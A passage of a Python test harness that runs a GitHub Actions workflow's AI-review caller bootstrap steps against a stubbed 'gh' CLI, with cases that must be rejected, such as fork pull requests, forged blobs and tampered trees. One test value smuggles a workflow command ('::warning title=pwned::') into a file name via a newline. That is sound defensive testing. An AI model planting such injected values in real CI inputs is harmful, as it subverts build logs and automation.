#!/usr/bin/env python3
"""Execute gate-rearm.yml's stale review caller bootstrap steps against stubs.

The bootstrap (ADR 0227, #1696) lets the trusted arm authorize the one pull
request a stale default-branch review caller cannot authorize: the byte-exact
generated update of that caller to a current canonical revision. Every case runs
the real named workflow steps; the stub `gh` serves fixture API responses.
"""
from __future__ import annotations

import base64
import concurrent.futures
import functools
import hashlib
import json
import os
import re
import subprocess
import sys
import tempfile
import threading
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parents[2]
WORKFLOW = ROOT / ".github/workflows/gate-rearm.yml"
GENERATOR = ROOT / "scripts/gen-ai-review-caller.sh"
FRAGMENT_GENERATOR = ROOT / "scripts/gen-ai-review-caller-bootstrap-fragment.sh"
HISTORICAL_BASE_CALLER = ROOT / "scripts/ci-gate/fixtures/historical-ai-review-caller-68b823.yml"
HISTORICAL_BASE_CALLER_SHA256 = {
    "29d9311938dd6ab178b4f847ed5b3d1dfb50abb303e510abe817eab80ac0e810",
    "92a1e3dc746ef6c6afee056b848db57c31160fc3f6354af294599fbcce370604",
    "977d3cf42906c092f4bd79c05dec45452c17561d05d4cd12da73f1610a71eab8",
}

TARGET_REPO = "Verjson/example"
API_REPO = "verJSON/example"
PR_NUMBER = "7"
CALLER = ".github/workflows/ai-review-merge.yml"
FLOOR = "65529002f4fecf2a5bb634047b07ead3ff0bdeaa"
MINIMUM_SAFE = "4d95c2ee5884ae2a4eb0732b655dbd43b7211262"
STALE = "68b823b133dabc8d8e9f11f9ab5c179e78ae5692"
CONTRACT = "1111111111111111111111111111111111111111"
MAIN = "2222222222222222222222222222222222222222"
HEAD = "3333333333333333333333333333333333333333"
MAIN_TREE = "4444444444444444444444444444444444444444"
HEAD_TREE = "5555555555555555555555555555555555555555"
CANONICAL = "repos/Verjson/.github"
NONCE = "a" * 64
EXTERNAL_ID = f"ai-review:v1:{TARGET_REPO}:{PR_NUMBER}:{HEAD}:7001:1:{NONCE}"


def policy(authority: str | None) -> str:
    document = {"actor": "trusted-arm", "actor_permission": "automation", "budget_usd": "auto",
                "explicit_rereview": False, "fallback_budget_usd": "", "fallback_model": "",
                "model": "auto", "pricing_version": "anthropic-native-v1", "provider": "anthropic"}
    if authority is not None:
        document["authority"] = authority
    encoded = base64.urlsafe_b64encode(json.dumps(document, sort_keys=True).encode()).decode()
    return encoded.rstrip("=")

failures = 0
failures_lock = threading.Lock()
# Each concurrent check collects its report lines here; run_checks prints them in
# submission order, so the log reads exactly as a serial run would.
check_output = threading.local()


def report(ok: bool, name: str, result: subprocess.CompletedProcess | None = None) -> None:
    global failures
    lines = [("ok   - " if ok else "FAIL - ") + name]
    if not ok:
        with failures_lock:
            failures += 1
        if result is not None:
            # JSON-escaped so step output (which quotes untrusted paths) cannot emit commands.
            tail = (result.stdout + result.stderr)[-600:]
            lines.append(f"       exit={result.returncode} output-tail={json.dumps(tail)}")
    sink = getattr(check_output, "lines", None)
    if sink is None:
        print("\n".join(lines))
    else:
        sink.extend(lines)


def generate_caller(sha: str) -> bytes:
    return subprocess.run(["bash", str(GENERATOR), sha], check=True, capture_output=True).stdout


assert len(HISTORICAL_BASE_CALLER.read_bytes()) == 1603
assert hashlib.sha256(HISTORICAL_BASE_CALLER.read_bytes()).hexdigest() in HISTORICAL_BASE_CALLER_SHA256


def digest(sha: str) -> str:
    return hashlib.sha256(generate_caller(sha)).hexdigest()


def mirror(sha: str) -> bytes:
    caller_digest = (
        hashlib.sha256(HISTORICAL_BASE_CALLER.read_bytes()).hexdigest()
        if sha == STALE
        else digest(sha)
    )
    return (f"const reviewCallerContractSha = '{sha}';\n"
            f"const reviewCallerDigest = '{caller_digest}';\n").encode()


CI_CALLER = ".github/workflows/ci.yml"
CI_STALE = "ab93610d0b393005aed186f4aa17c75a549cea17"
GATE_CALLER = ".github/workflows/gate-rearm.yml"
LABEL_CALLER = ".github/workflows/ai-review-label-rearm.yml"
PRIVILEGED_CALLER = ".github/workflows/ai-privileged-merge.yml"
RETRY_CALLER = ".github/workflows/ai-promotion-retry.yml"
RUNNER_STALE = "2d1ea177fdafe361f9369526cbab8bc05f9e476d"
GATE_GUARD = "635aca975b1aa93660138875ba9616b27693476f"
GATE_COMPOSED = "ae70e4ef0a70fa446fc6583a2473f2b4e68eac36"
GATE_PRECOMPOSED = "e7db320ec8c63d36678623849f53b9fd88b1b0cb"
LABEL_SPLIT = "0f8aead1065df13ef8cf232f7f2527c7d35da8a1"
PRIVILEGED_TEMPLATE = "0bc98a81b6f42744d23ec1cc9af8e7053d324bf8"
# The privileged and retry callers' statuses epoch (ADR 0249 amendment 2026-12-18).
PRIVILEGED_STATUSES = "b83a131a644eaf6d352e121645527e5b4b5bc358"
TEMPLATE_BOUNDARIES = (GATE_GUARD, GATE_COMPOSED, GATE_PRECOMPOSED, LABEL_SPLIT, PRIVILEGED_TEMPLATE, PRIVILEGED_STATUSES)
# Ancestors verified with git merge-base --is-ancestor against those commits.
STALE_TEMPLATE_ANCESTORS = {GATE_PRECOMPOSED, PRIVILEGED_TEMPLATE}
RUNNER_TEMPLATE_ANCESTORS = {GATE_PRECOMPOSED, GATE_COMPOSED, LABEL_SPLIT, PRIVILEGED_TEMPLATE}
CURRENT_TEMPLATE_ANCESTORS = set(TEMPLATE_BOUNDARIES)
CHECKS = '[{"app_id":1,"name":"build-test","workflow_id":2,"workflow_path":".github/workflows/ci.yml"}]'
OTHER_CHECKS = '[{"app_id":9,"name":"lint","workflow_id":8,"workflow_path":".github/workflows/actionlint.yml"}]'
RETRY_NAMES = '["CI"]'
OTHER_RETRY_NAMES = '["Release"]'


def ci_caller(sha: str, workflow: str = "node-ci.yml", owner: str = "Verjson/.github", ref_suffix: str = "",
              node: str = "24.19.0") -> bytes:
    """A hand-written consumer CI caller of a canonical reusable workflow (no generator exists)."""
    return (
        "name: CI\n\non:\n  pull_request:\n\npermissions:\n  contents: read\n\njobs:\n"
        "  # Keep this job id stable.\n  ci:\n"
        f"    uses: {owner}/.github/workflows/{workflow}@{sha}{ref_suffix}\n"
        "    secrets:\n      NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}\n"
        f"    with:\n      node-version: '{node}'\n"
    ).encode()


def fragment(date: str, identity: str, stale: str = STALE, contract: str = CONTRACT) -> tuple[str, bytes]:
    content = subprocess.run(["bash", str(FRAGMENT_GENERATOR), date, identity, stale, contract],
                             check=True, capture_output=True).stdout
    return f"NEXT/{date}-issue-{identity}-ai-review-caller-bootstrap.md", content


INJECTED_PATH = "src/x\n::warning title=pwned::owned.ts"


def live_commands(text: str) -> list[str]:
    """Workflow-command lines the runner would execute: outside every stop-commands region."""
    live, token = [], None
    for line in text.splitlines():
        if token is None:
            match = re.fullmatch(r"::stop-commands::([0-9a-f]{32})", line)
            if match:
                token = match[1]
            elif line.lstrip().startswith("::"):
                live.append(line)
        elif line == f"::{token}::":
            token = None
    if token is not None:
        live.append("<unterminated stop-commands region>")
    return live


def git_blob_sha(content: bytes) -> str:
    return hashlib.sha1(b"blob %d\0" % len(content) + content).hexdigest()


def arm_steps(text: str | None = None) -> dict[str, dict]:
    steps = yaml.safe_load(text if text is not None else WORKFLOW.read_text(encoding="utf-8"))["jobs"]["arm"]["steps"]
    return {step.get("id") or step.get("name"): step for step in steps}


class Consumer:
    """A consumer repository state: a protected main commit and one PR head."""

    def __init__(self) -> None:
        self.base = {CALLER: HISTORICAL_BASE_CALLER.read_bytes(), "README.md": b"# example\n"}
        self.head = dict(self.base)
        self.head[CALLER] = generate_caller(CONTRACT)
        self.modes: dict[tuple[str, str], str] = {}
        self.types: dict[tuple[str, str], str] = {}
        self.canonical = {
            f"{FLOOR}...{STALE}": "behind",
            f"{MINIMUM_SAFE}...{CONTRACT}": "ahead",
            f"{STALE}...{CONTRACT}": "ahead",
            f"{CONTRACT}...main": "ahead",
            f"{CI_STALE}...{CONTRACT}": "ahead",
        }
        self.overrides: dict[str, object] = {}
        self.missing: set[str] = set()
        self.tree_edits: dict[str, object] = {}

    def tree(self, side: str, files: dict[str, bytes], sha: str) -> dict:
        entries = []
        for path, content in sorted(files.items()):
            entries.append({
                "path": path,
                "mode": self.modes.get((side, path), "100644"),
                "type": self.types.get((side, path), "blob"),
                "sha": git_blob_sha(content),
                "size": len(content),
            })
        listing = {"sha": sha, "truncated": False, "tree": entries}
        if side in self.tree_edits:
            self.tree_edits[side](listing)
        return listing

    def routes(self) -> dict[str, object]:
        changed = sorted(p for p in set(self.base) | set(self.head) if self.base.get(p) != self.head.get(p))
        files = []
        for path in changed:
            status = "added" if path not in self.base else "removed" if path not in self.head else "modified"
            files.append({"filename": path, "status": status})
        routes: dict[str, object] = {
            f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}": {
                "state": "open",
                "changed_files": len(changed),
                "head": {"sha": HEAD, "repo": {"full_name": API_REPO}},
                "base": {"ref": "main", "repo": {"full_name": API_REPO}},
            },
            f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}/files?per_page=100": files,
            f"repos/{TARGET_REPO}/branches/main": {"protected": True, "commit": {"sha": MAIN}},
            f"repos/{TARGET_REPO}/compare/{MAIN}...{HEAD}": {
                "status": "ahead", "ahead_by": 1, "behind_by": 0,
                "base_commit": {"sha": MAIN}, "merge_base_commit": {"sha": MAIN},
            },
            f"repos/{TARGET_REPO}/git/commits/{MAIN}": {"sha": MAIN, "tree": {"sha": MAIN_TREE}},
            f"repos/{TARGET_REPO}/git/commits/{HEAD}": {"sha": HEAD, "tree": {"sha": HEAD_TREE}},
            f"repos/{TARGET_REPO}/git/trees/{MAIN_TREE}?recursive=1": self.tree("base", self.base, MAIN_TREE),
            f"repos/{TARGET_REPO}/git/trees/{HEAD_TREE}?recursive=1": self.tree("head", self.head, HEAD_TREE),
        }
        for content in list(self.base.values()) + list(self.head.values()):
            sha = git_blob_sha(content)
            routes[f"repos/{TARGET_REPO}/git/blobs/{sha}"] = {
                "sha": sha, "size": len(content), "encoding": "base64",
                "content": base64.encodebytes(content).decode(),
            }
        for pair, status in self.canonical.items():
            base, head = pair.split("...")
            routes[f"{CANONICAL}/compare/{pair}"] = {
                "status": status,
                "ahead_by": 1 if status in ("ahead", "diverged") else 0,
                "behind_by": 1 if status in ("behind", "diverged") else 0,
                "base_commit": {"sha": base},
                "merge_base_commit": {"sha": base if status in ("ahead", "identical") else "9" * 40},
            }
        routes[f"repos/{TARGET_REPO}/check-runs/9001"] = {
            "id": 9001, "name": "AI review authorization", "head_sha": HEAD,
            "external_id": EXTERNAL_ID, "app": {"id": 15368, "slug": "github-actions"},
            "status": "in_progress", "conclusion": None,
        }
        routes.update(self.overrides)
        for path in self.missing:
            routes.pop(path, None)
        return routes


GH_STUB = r"""#!/usr/bin/env python3
import json, os, sys
args = sys.argv[1:]
with open(os.environ["GH_CALLS"], "a", encoding="utf-8") as log:
    log.write(json.dumps({"token": os.environ.get("GH_TOKEN", ""), "args": args}) + "\n")
routes = json.load(open(os.environ["GH_ROUTES"], encoding="utf-8"))
state_path = os.environ["GH_STATE"]
state = json.load(open(state_path, encoding="utf-8")) if os.path.exists(state_path) else {}
if args[:1] != ["api"]:
    sys.exit(2)
rest = args[1:]
method = "GET"
if rest[:1] == ["--method"]:
    method, rest = rest[1], rest[2:]
path, fields = rest[0], {}
index = 1
while index < len(rest):
    if rest[index] == "-f":
        key, _, value = rest[index + 1].partition("=")
        fields[key] = value
        index += 2
    else:
        index += 1
fail = os.environ.get("GH_FAIL", "")
if fail and fail in method + " " + path:
    sys.exit(1)
if method == "POST" and path.endswith("/reviews"):
    review = {"id": 555, "state": "APPROVED", "commit_id": fields.get("commit_id"),
              "user": {"login": os.environ.get("REVIEW_LOGIN", "verjson-ai-review[bot]")},
              "body": fields.get("body", "")}
    if fields.get("event") != "APPROVE":
        review["state"] = "COMMENTED"
    state["review"] = review
    json.dump(state, open(state_path, "w", encoding="utf-8"))
    print(json.dumps(review))
    sys.exit(0)
if method == "GET" and path.endswith("/reviews/555") and "review" in state:
    print(json.dumps(state["review"]))
    sys.exit(0)
if method == "PATCH" and "/check-runs/" in path:
    check = dict(state.get("check") or routes.get(path, {}))
    check.update({"status": fields.get("status"), "conclusion": fields.get("conclusion"),
                  "output": {"title": fields.get("output[title]"), "summary": fields.get("output[summary]")}})
    state["check"] = check
    json.dump(state, open(state_path, "w", encoding="utf-8"))
    print(json.dumps(check))
    sys.exit(0)
if method != "GET" or path not in routes:
    sys.stderr.write("stub: no route for " + method + " " + path + "\n")
    sys.exit(1)
if "/check-runs/" in path and "check" in state:
    print(json.dumps(state["check"]))
    sys.exit(0)
if isinstance(routes[path], dict) and "__raw__" in routes[path]:
    sys.stdout.write(routes[path]["__raw__"])
    sys.exit(0)
sys.stdout.write(json.dumps(routes[path]))
"""


STEP_ENVIRONMENT_ALLOWLIST = frozenset({"PATH", "LD_LIBRARY_PATH", "LANG", "TMPDIR", "pythonLocation"})
BOOTSTRAP_PROGRAM = "review-caller-bootstrap.py"

# complete() runs the same bootstrap step against the same consumer for nearly
# every case, and only its outputs and the proof program it writes to RUNNER_TEMP
# reach bootstrap-complete. Keyed by everything that step reads (#1997).
bootstrap_cache: dict[tuple[str, str, str], tuple[dict[str, str], bytes | None]] = {}
bootstrap_cache_lock = threading.Lock()


class Harness:
    def __init__(self, workflow_text: str | None = None) -> None:
        self.tmp = Path(tempfile.mkdtemp())
        (self.tmp / "bin").mkdir()
        stub = self.tmp / "bin/gh"
        stub.write_text(GH_STUB, encoding="utf-8")
        stub.chmod(0o755)
        self.steps = arm_steps(workflow_text)
        self.path_prefix = ""

    def reset_state(self) -> None:
        (self.tmp / "state.json").unlink(missing_ok=True)

    def recorded(self) -> list[dict]:
        return [json.loads(line) for line in self.calls.read_text(encoding="utf-8").splitlines()]

    def eligible(self, consumer: Consumer) -> bool:
        result, outputs = self.run_step("bootstrap", consumer)
        self.last = result
        if result.returncode != 0:
            raise AssertionError(f"classification step failed: {result.stderr}")
        return outputs.get("eligible") == "true"

    def complete(self, consumer: Consumer, authority: str | None = "ai-merge", later: Consumer | None = None,
                 **overrides: str):
        self.reset_state()
        outputs = self.bootstrap_outputs(consumer)
        consumer = later or consumer
        env = {
            "EXPECTED_EXTERNAL_ID": EXTERNAL_ID,
            "REVIEW_POLICY": policy(authority),
            "BOOTSTRAP_ELIGIBLE": outputs.get("eligible", ""),
            "STALE_SHA": outputs.get("stale_sha", ""),
            "CONTRACT_SHA": outputs.get("contract_sha", ""),
            "APP_TOKEN": "app-token",
            "APP_SLUG": "verjson-ai-review",
            "MINTED_APP_SLUG": "verjson-ai-review",
            "INSTALLATION_ID": "42",
            "GITHUB_RUN_ID": "7001",
        }
        env.update(overrides)
        result, completion = self.run_step("bootstrap-complete", consumer, env)
        return result, completion, self.recorded()

    def bootstrap_outputs(self, consumer: Consumer) -> dict[str, str]:
        step = self.steps.get("bootstrap")
        if step is None:
            raise AssertionError("arm step 'bootstrap' is missing")
        key = (step["run"], json.dumps(consumer.routes(), sort_keys=True), self.path_prefix)
        program = self.tmp / BOOTSTRAP_PROGRAM
        with bootstrap_cache_lock:
            cached = bootstrap_cache.get(key)
        if cached is None:
            # The program bootstrap-complete runs is the one this step wrote, or
            # none: never a stale copy from an earlier step in this harness.
            program.unlink(missing_ok=True)
            result, outputs = self.run_step("bootstrap", consumer)
            cached = (outputs, program.read_bytes() if program.exists() else None)
            # A failed run is not cached, so a transient failure costs one case
            # rather than every case that shares the key.
            if result.returncode == 0:
                with bootstrap_cache_lock:
                    bootstrap_cache.setdefault(key, cached)
        elif cached[1] is None:
            program.unlink(missing_ok=True)
        else:
            program.write_bytes(cached[1])
        return dict(cached[0])

    def run_step(self, step_id: str, consumer: Consumer, extra_env: dict[str, str] | None = None):
        step = self.steps.get(step_id)
        if step is None:
            raise AssertionError(f"arm step {step_id!r} is missing")
        script = self.tmp / f"{step_id}.sh"
        script.write_text(step["run"], encoding="utf-8")
        routes = self.tmp / "routes.json"
        routes.write_text(json.dumps(consumer.routes()), encoding="utf-8")
        output = self.tmp / f"{step_id}.out"
        output.write_text("", encoding="utf-8")
        calls = self.tmp / "calls.jsonl"
        calls.write_text("", encoding="utf-8")
        self.calls = calls
        # Allowlist, never a denylist: BASH_ENV, ENV, or an exported BASH_FUNC_gh%% would
        # shadow the stubs. PATH locates the tools the step runs (bash, jq, openssl, python3).
        # LD_LIBRARY_PATH and pythonLocation keep setup-python's shared-libpython build
        # loadable (actions-ci run 38495189807). LANG/LC_* keep text handling identical to
        # the job. TMPDIR keeps mktemp on the runner's temporary filesystem. The harness
        # sets its own HOME, RUNNER_TEMP, and fake tokens below.
        env = {key: value for key, value in os.environ.items()
               if key in STEP_ENVIRONMENT_ALLOWLIST or key.startswith("LC_")}
        env |= {
            "PATH": f"{self.path_prefix}{self.tmp / 'bin'}:{os.environ['PATH']}",
            "HOME": str(self.tmp),
            "RUNNER_TEMP": str(self.tmp),
            "GITHUB_OUTPUT": str(output),
            "GH_ROUTES": str(routes),
            "GH_CALLS": str(calls),
            "GH_STATE": str(self.tmp / "state.json"),
            "GH_TOKEN": "actions-token",
            "ACTIONS_TOKEN": "actions-token",
            "TARGET_REPO": TARGET_REPO,
            "AI_REVIEW_DISPATCH_WORKFLOW": "ai-review-merge.yml",
            "PR_NUMBER": PR_NUMBER,
            "DEFAULT_BRANCH": "main",
            "EXPECTED_HEAD_SHA": HEAD,
            "CHECK_ID": "9001",
            "GITHUB_SERVER_URL": "https://github.com",
        }
        env.update(extra_env or {})
        result = subprocess.run(["bash", "-e", str(script)], env=env, capture_output=True, text=True)
        outputs = dict(
            line.split("=", 1) for line in output.read_text(encoding="utf-8").splitlines() if "=" in line
        )
        return result, outputs


def mutated(old: str, new: str) -> str | None:
    text = WORKFLOW.read_text(encoding="utf-8")
    return text.replace(old, new) if text.count(old) == 1 else None


def tamper(content: bytes) -> bytes:
    return content + b"# hand edited\n"


def ensure_revision(revision: str) -> None:
    """Make `revision` readable under a shallow actions-ci checkout (#2003)."""
    probe = subprocess.run(
        ["git", "cat-file", "-e", f"{revision}^{{commit}}"],
        cwd=ROOT,
        capture_output=True,
    )
    if probe.returncode == 0:
        return
    subprocess.run(
        ["python3", str(ROOT / "scripts" / "shared_checkout_fetch.py"), "ensure-commit", str(ROOT), revision],
        check=True,
        capture_output=True,
    )


def run_generator(revision: str | None, script: str, args: list[str]) -> bytes:
    """Generator bytes at `revision`, or the working tree when revision is None."""
    if revision is None:
        return subprocess.run(["bash", str(ROOT / "scripts" / script), *args], check=True, capture_output=True).stdout
    ensure_revision(revision)
    source = subprocess.run(["git", "show", f"{revision}:scripts/{script}"], check=True, capture_output=True, cwd=ROOT).stdout
    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / script
        path.write_bytes(source)
        path.chmod(0o755)
        return subprocess.run(["bash", str(path), *args], check=True, capture_output=True).stdout


def recognize_templates(consumer: Consumer, stale: str, contract: str, stale_has: set[str], contract_has: set[str]) -> Consumer:
    for boundary in TEMPLATE_BOUNDARIES:
        consumer.canonical[f"{boundary}...{stale}"] = "ahead" if boundary in stale_has else "behind"
        consumer.canonical[f"{boundary}...{contract}"] = "ahead" if boundary in contract_has else "behind"
    return consumer


def generated_gate_files(stale: str, contract: str) -> dict[str, tuple[bytes, bytes]]:
    """Base bytes from the generator at the stale revision; head bytes from the current generator."""
    gate = (
        run_generator(stale, "gen-gate-rearm-caller.sh", [stale]),
        run_generator(None, "gen-gate-rearm-caller.sh", [contract]),
    )
    label = (
        run_generator(stale, "gen-ai-review-label-rearm-caller.sh", [stale]),
        run_generator(None, "gen-ai-review-label-rearm-caller.sh", [contract]),
    )
    privileged = (
        run_generator(stale, "gen-privileged-merge-caller.sh", [stale, CHECKS]),
        run_generator(None, "gen-privileged-merge-caller.sh", [contract, CHECKS]),
    )
    retry = (
        run_generator(stale, "gen-privileged-merge-caller.sh", [stale, "--retry", RETRY_NAMES, CHECKS]),
        run_generator(None, "gen-privileged-merge-caller.sh", [contract, "--retry", RETRY_NAMES, CHECKS]),
    )
    return {GATE_CALLER: gate, LABEL_CALLER: label, PRIVILEGED_CALLER: privileged, RETRY_CALLER: retry}


def add_files(consumer: Consumer, **files: tuple[bytes | None, bytes | None]) -> Consumer:
    for path, (before, after) in files.items():
        if before is not None:
            consumer.base[path] = before
        elif path in consumer.base:
            del consumer.base[path]
        if after is not None:
            consumer.head[path] = after
        elif path in consumer.head:
            del consumer.head[path]
    return consumer


def shared_pin_mirror(stale: str, contract: str, before_digest: str, after_digest: str, *, keep_node: bool) -> tuple[bytes, bytes]:
    node = stale if keep_node else contract
    before = (
        f"const reviewCaller = '{stale}';\nconst nodeCi = '{stale}';\nconst gate = '{stale}';\n"
        f"const reviewDigest = '{before_digest}';\n"
    ).encode()
    after = (
        f"const reviewCaller = '{contract}';\nconst nodeCi = '{node}';\nconst gate = '{contract}';\n"
        f"const reviewDigest = '{after_digest}';\n"
    ).encode()
    return before, after


def with_files(**files: bytes) -> Consumer:
    consumer = Consumer()
    for path, (before, after) in files.items():
        if before is not None:
            consumer.base[path] = before
        if after is not None:
            consumer.head[path] = after
    return consumer


def compare_override(consumer: Consumer, pair: str, status: str, merge_base: str | None = None,
                     base_commit: str | None = None) -> Consumer:
    base, _ = pair.split("...")
    consumer.overrides[f"{CANONICAL}/compare/{pair}"] = {
        "status": status, "ahead_by": 1, "behind_by": 1 if status in ("behind", "diverged") else 0,
        "base_commit": {"sha": base_commit or base}, "merge_base_commit": {"sha": merge_base or base},
    }
    return consumer


def pull_override(consumer: Consumer, **fields: object) -> Consumer:
    pull = consumer.routes()[f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}"]
    for key, value in fields.items():
        target = pull
        *parents, leaf = key.split("__")
        for parent in parents:
            target = target[parent]
        target[leaf] = value
    consumer.overrides[f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}"] = pull
    return consumer


wedged_cases: dict[str, Consumer] = {}


def ineligible_cases() -> list[tuple[str, Consumer, tuple[str, str] | None]]:
    """(behavior, consumer state, guard mutation that must make the case pass wrongly)."""
    cases: list[tuple[str, Consumer, tuple[str, str] | None]] = []

    def add(name, consumer, mutation=None):
        cases.append((name, consumer, mutation))

    historical_proposal = Consumer()
    historical_proposal.head[CALLER] = HISTORICAL_BASE_CALLER.read_bytes().replace(STALE.encode(), CONTRACT.encode())
    add("a historical caller template cannot be proposed", historical_proposal)
    unknown_historical_base = Consumer()
    unknown_historical_base.base[CALLER] += b"# unrecognized template change\n"
    add("an unrecognized historical base caller is not a bootstrap", unknown_historical_base,
        ('base_caller == render_caller(stale) or base_digest in HISTORICAL_BASE_CALLER_SHA256,', 'True,'))

    add("a closed pull request is not a bootstrap", pull_override(Consumer(), state="closed"),
        ('require(pull.get("state") == "open",', 'require(True,'))
    add("a moved head is not a bootstrap", pull_override(Consumer(), head__sha="6" * 40),
        ('require(pull["head"]["sha"] == head,', 'require(True,'))
    add("a pull request into another branch is not a bootstrap", pull_override(Consumer(), base__ref="release"),
        ('require(pull["base"]["ref"] == branch,', 'require(True,'))
    add("a fork pull request is not a bootstrap",
        pull_override(Consumer(), head__repo={"full_name": "attacker/example"}),
        ('require(same_repository(pull["head"]["repo"]["full_name"], repo)', 'require(True or same_repository(pull["head"]["repo"]["full_name"], repo)'))
    large = Consumer()
    for index in range(32):
        large.base[f"tests/pins-{index}.test.ts"] = mirror(STALE)
        large.head[f"tests/pins-{index}.test.ts"] = mirror(CONTRACT)
    add("a pull request over the path budget is not a bootstrap", large,
        ("0 < changed_files <= MAX_PATHS,", "0 < changed_files,"))
    partial = Consumer()
    partial.overrides[f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}/files?per_page=100"] = []
    add("an incomplete pull request file list is not a bootstrap", partial, None)
    repeated = Consumer()
    repeated.overrides[f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}/files?per_page=100"] = [
        {"filename": CALLER, "status": "modified"}, {"filename": CALLER, "status": "modified"}]
    pull_override(repeated, changed_files=2)
    add("a file list repeating a path is not a bootstrap", repeated,
        ('require(len(names) == len(listed), "pull request file list repeats a path")',
         'require(True, "pull request file list repeats a path")'))
    hidden = with_files(**{"tests/pins.test.ts": (mirror(STALE), mirror(CONTRACT))})
    hidden.overrides[f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}/files?per_page=100"] = [
        {"filename": CALLER, "status": "modified"}]
    pull_override(hidden, changed_files=1)
    add("a file list that disagrees with the exact trees is not a bootstrap", hidden,
        ('require(changed == names,', 'require(True,'))
    unprotected = Consumer()
    unprotected.overrides[f"repos/{TARGET_REPO}/branches/main"] = {"protected": False, "commit": {"sha": MAIN}}
    add("an unprotected default branch admits no bootstrap", unprotected,
        ('require(protected.get("protected") is True,', 'require(True,'))
    behind = Consumer()
    behind.overrides[f"repos/{TARGET_REPO}/compare/{MAIN}...{HEAD}"] = {
        "status": "diverged", "ahead_by": 1, "behind_by": 2,
        "base_commit": {"sha": MAIN}, "merge_base_commit": {"sha": "7" * 40}}
    add("a head that does not descend from the protected tip is not a bootstrap", behind,
        ('require(comparison.get("status") == "ahead" and comparison.get("behind_by") == 0', 'require(True or comparison.get("status") == "ahead" and comparison.get("behind_by") == 0'))
    truncated = Consumer()
    truncated.tree_edits["head"] = lambda listing: listing.update(truncated=True)
    add("a truncated tree listing is not a bootstrap", truncated,
        ('require(listing.get("truncated") is False,', 'require(True,'))
    duplicate = Consumer()
    forged = generate_caller(CONTRACT) + b"  extra: true\n"
    duplicate.overrides[f"repos/{TARGET_REPO}/git/blobs/{git_blob_sha(forged)}"] = {
        "sha": git_blob_sha(forged), "size": len(forged), "encoding": "base64",
        "content": base64.encodebytes(forged).decode()}
    duplicate.tree_edits["head"] = lambda listing: listing["tree"].insert(0, {
        "path": "README.md", "mode": "100644", "type": "blob", "sha": git_blob_sha(forged)})
    add("a tree listing that repeats a path is not a bootstrap", duplicate,
        ('require(entry["path"] not in entries,', 'require(True,'))
    substituted = Consumer()
    substitute_sha = "f" * 40
    substituted.overrides[f"repos/{TARGET_REPO}/git/blobs/{substitute_sha}"] = {
        "sha": substitute_sha, "size": len(generate_caller(CONTRACT)), "encoding": "base64",
        "content": base64.encodebytes(generate_caller(CONTRACT)).decode()}

    def point_caller_at_substitute(listing):
        for entry in listing["tree"]:
            if entry["path"] == CALLER:
                entry["sha"] = substitute_sha
    substituted.tree_edits["head"] = point_caller_at_substitute
    add("blob bytes that do not hash to the tree's object ID are rejected", substituted,
        ('require(len(content) == size and git_blob_sha(content) == sha,', 'require(len(content) == size,'))
    add("a hand-edited proposed caller is not a bootstrap",
        with_files(**{CALLER: (generate_caller(STALE), tamper(generate_caller(CONTRACT)))}),
        ('require(head_caller == render_caller(contract),', 'require(True,'))
    add("a default-branch caller that already contains the casing repair admits no bootstrap",
        compare_override(Consumer(), f"{FLOOR}...{STALE}", "ahead"),
        ('require(floor_to_stale.get("status") in ("behind", "diverged"),', 'require(True,'))
    min_safe_guard = ('require(contains(MINIMUM_SAFE_REVIEW, contract),', 'require(True,')
    add("a proposed revision before the casing repair is not a bootstrap",
        compare_override(Consumer(), f"{MINIMUM_SAFE}...{CONTRACT}", "behind"), min_safe_guard)
    add("a proposed revision between the casing repair and the minimum safe review fix is not a bootstrap",
        compare_override(Consumer(), f"{MINIMUM_SAFE}...{CONTRACT}", "behind"), min_safe_guard)
    add("a proposed revision that does not descend from the stale pin is not a bootstrap",
        compare_override(Consumer(), f"{STALE}...{CONTRACT}", "diverged"),
        ('require(contains(stale, contract),', 'require(True,'))
    add("a proposed revision absent from canonical main is not a bootstrap",
        compare_override(Consumer(), f"{CONTRACT}...main", "diverged"),
        ('require(contains(contract, "main"),', 'require(True,'))
    add("an ahead comparison whose merge base is not the older commit proves nothing",
        compare_override(Consumer(), f"{MINIMUM_SAFE}...{CONTRACT}", "ahead", merge_base="8" * 40),
        ('or (status == "ahead" and comparison["merge_base_commit"]["sha"] == older))', 'or status == "ahead")'))
    add("a canonical comparison of a different base proves nothing",
        compare_override(Consumer(), f"{FLOOR}...{STALE}", "behind", base_commit="8" * 40),
        ('require(comparison["base_commit"]["sha"] == base,', 'require(True,'))
    path_rule = ('require(not folded.startswith(".github/") and folded.rsplit("/", 1)[-1] not in ("action.yml", "action.yaml"),',
                 'require(True,')
    add("a pin swap in workflow configuration is not a bootstrap",
        with_files(**{".github/pins.json": (mirror(STALE), mirror(CONTRACT))}), path_rule)
    add("a pin swap in action metadata is not a bootstrap",
        with_files(**{"tools/check/action.yml": (mirror(STALE), mirror(CONTRACT))}), path_rule)
    folded_rule = ('path.casefold()', 'path')
    add("a pin swap under a mixed-case .GitHub directory is not a bootstrap",
        with_files(**{".GitHub/pins.json": (mirror(STALE), mirror(CONTRACT))}), folded_rule)
    add("a pin swap in mixed-case Action.yml metadata is not a bootstrap",
        with_files(**{"tools/check/Action.yml": (mirror(STALE), mirror(CONTRACT))}), folded_rule)
    add("a mirror that changes more than the pin and digest is not a bootstrap",
        with_files(**{"tests/pins.test.ts": (mirror(STALE), mirror(CONTRACT) + b"export const extra = 1;\n")}),
        ("require(subset_substituted(before, after, swaps),",
         "require(after != before,"))
    executable = with_files(**{"tests/pins.test.ts": (mirror(STALE), mirror(CONTRACT))})
    executable.modes[("head", "tests/pins.test.ts")] = "100755"
    add("a mirror that becomes executable is not a bootstrap", executable,
        ('require(mode == "100644", "only regular non-executable files may change")',
         'require(True, "only regular non-executable files may change")'))
    submodule = with_files(**{"vendor/lib": (mirror(STALE), mirror(CONTRACT))})
    for side in ("base", "head"):
        submodule.types[(side, "vendor/lib")] = "commit"
        submodule.modes[(side, "vendor/lib")] = "160000"
    kind_guard = ('require(kind == "blob", "submodules and other non-blob entries may not change")',
